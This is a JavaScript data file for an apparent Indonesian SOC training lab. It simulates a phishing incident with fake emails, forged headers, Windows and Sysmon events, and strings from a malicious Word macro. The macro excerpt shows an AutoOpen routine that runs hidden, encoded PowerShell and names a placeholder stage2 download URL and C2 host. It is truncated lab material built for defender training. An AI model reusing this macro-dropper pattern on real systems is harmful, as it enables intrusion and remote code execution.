// Data workstation SOC: email, event Windows, artefak bukti insiden.
import { HASH, DOM, IP, VID } from "@shared/iocs.js";

export { HASH, DOM, IP, VID };

export const MAILS = [
  { id: 1, from: '"Layanan Saksi" <layanan-saksi@' + DOM + ">", to: "bayu.firmansyah@samudra-logistik.example", subj: "[FWD dari Bayu] [URGENT] Surat Panggilan Saksi - verifikasi 2 JAM", time: "Mon 23 Nov 2026 11:08",
    body: "---- Diteruskan oleh Bayu Firmansyah (SLN-LT-0231) ----\nSaya sempat membuka lampirannya, lalu ada flashdisk asing di PC saya. Mohon dicek.\n\nYth. Bapak/Ibu,\n\nAnda dipanggil sebagai saksi. Buka lampiran, aktifkan konten (Enable Content), lalu verifikasi di http://" + DOM + "/login dalam 2 JAM, atau dikenakan sanksi.\n\nMasukkan NIP, password dan KODE OTP.\n\nHormat kami,\nLayanan Saksi", att: "surat_panggilan_kejari.docm (disalin ke C:\\IR\\evidence)",
    hdr: [["From", '"Layanan Saksi" <layanan-saksi@' + DOM + ">", ""], ["Reply-To", "<bounce@mailer.203-0-113-47.example>", "bad"], ["Return-Path", "<bounce@mailer.203-0-113-47.example>", "bad"],
      ["Received", "from mail-relay.203-0-113-47.example ([" + IP + "]) by mx.samudra-logistik.example; Mon, 23 Nov 2026 10:57:03 +0700", "bad"],
      ["Authentication-Results", "spf=fail (sender IP " + IP + "); dkim=none; dmarc=fail", "bad"], ["X-Mailer", "PHPMailer 5.2 (bulk)", "bad"], ["Message-ID", "<8841.17.leak@mailer.203-0-113-47.example>", ""]] },
  { id: 2, from: "HR Samudra <hr@samudra-logistik.example>", to: "all-staff@samudra-logistik.example", subj: "Buletin internal November", time: "Mon 23 Nov 2026 08:30",
    body: "Halo semua,\n\nBuletin bulan November sudah terbit di intranet.\n\nSalam,\nHR", att: "",
    hdr: [["From", "HR Samudra <hr@samudra-logistik.example>", ""], ["Return-Path", "<hr@samudra-logistik.example>", ""], ["Authentication-Results", "spf=pass; dkim=pass; dmarc=pass", "good"]] },
  { id: 3, from: "Dewi (Finance) <dewi@samudra-logistik.example>", to: "soc@samudra-logistik.example", subj: "Undangan rapat koordinasi besok 09.00", time: "Mon 23 Nov 2026 09:12",
    body: "Hai tim SOC,\n\nRapat koordinasi besok jam 09.00 di ruang 3.\n\nTerima kasih,\nDewi", att: "",
    hdr: [["From", "Dewi (Finance) <dewi@samudra-logistik.example>", ""], ["Return-Path", "<dewi@samudra-logistik.example>", ""], ["Authentication-Results", "spf=pass; dkim=pass; dmarc=pass", "good"]] }
];
export const EVENTS = [
  ["10:58:40", "11", "Sysmon", "FileCreate: C:\\Users\\bayu.f\\Downloads\\surat_panggilan_kejari.docm (Zone 3, web.whatsapp.example)", ""],
  ["10:59:02", "1", "Sysmon", "Process Create: WINWORD.EXE \"surat_panggilan_kejari.docm\"  Parent: explorer.exe", ""],
  ["10:59:20", "4624", "Security", "Logon type 2 - SLN\\bayu.f", ""],
  ["11:02:11", "6416", "Kernel-PnP", "New external device recognized: HID Keyboard Device  " + VID + " (Arduino LLC)  - TIDAK ada di whitelist", "usb"],
  ["11:02:14", "1", "Sysmon", "Process Create: powershell.exe -nop -w hidden -enc JABjAD0ATgBlAHcALQBPAGIAagBlAGMAdAAgAE4AZQB0AC4A...  Parent: explorer.exe", "ps"],
  ["11:02:16", "22", "Sysmon", "DNS query: " + DOM + " -> " + IP, "c2"],
  ["11:02:17", "3", "Sysmon", "Network connection: powershell.exe 10.20.4.31:51822 -> " + IP + ":443 (tcp)", "c2"],
  ["11:03:40", "4688", "Security", "Process Create: svchost.exe (normal)", ""]
];
export const EML1 = ["Return-Path: <bounce@mailer.203-0-113-47.example>", "Received: from mail-relay.203-0-113-47.example ([" + IP + "]) by mx.samudra-logistik.example; Mon, 23 Nov 2026 10:57:03 +0700",
  "From: \"Layanan Saksi\" <layanan-saksi@" + DOM + ">", "To: bayu.firmansyah@samudra-logistik.example", "Subject: [URGENT] Surat Panggilan Saksi - verifikasi 2 JAM",
  "Authentication-Results: spf=fail; dkim=none; dmarc=fail", "X-Mailer: PHPMailer 5.2 (bulk)", "Content-Type: multipart/mixed; boundary=\"b1\"", "",
  "--b1", "Content-Type: text/plain", "", "Anda dipanggil sebagai saksi. Buka lampiran dan verifikasi di http://" + DOM + "/login dalam 2 JAM.", "", "--b1",
  "Content-Type: application/vnd.ms-word.document.macroEnabled.12; name=\"surat_panggilan_kejari.docm\"", "Content-Disposition: attachment; filename=\"surat_panggilan_kejari.docm\"",
  "Content-Transfer-Encoding: base64", "", "UEsDBBQABgAIAAAAIQD5Z3xT... (dipotong)", "--b1--"].join("\n");
export const DOCM_STRINGS = ["PK..[Content_Types].xml", "word/vbaProject.bin", "Attribute VB_Name = \"ThisDocument\"", "Sub AutoOpen()", "  Dim s As String",
  "  s = \"powershell -nop -w hidden -enc JABjAD0ATgBlAHcALQBPAGIAagBlAGMAdAA...\"", "  CreateObject(\"WScript.Shell\").Run s, 0", "  ' stage2: http://" + DOM + "/stage2.ps1", "  ' fallback C2: " + IP + ":443", "End Sub"].join("\n");

const LAB_BASE = Date.UTC(2026, 10, 23, 4, 15, 0), LAB_T0 = Date.now();

/** Jam lab: mulai 23 Nov 2026 11:15 WIB dan berjalan sejak halaman dibuka. */
export const labNow = () => new Date(LAB_BASE + (Date.now() - LAB_T0));
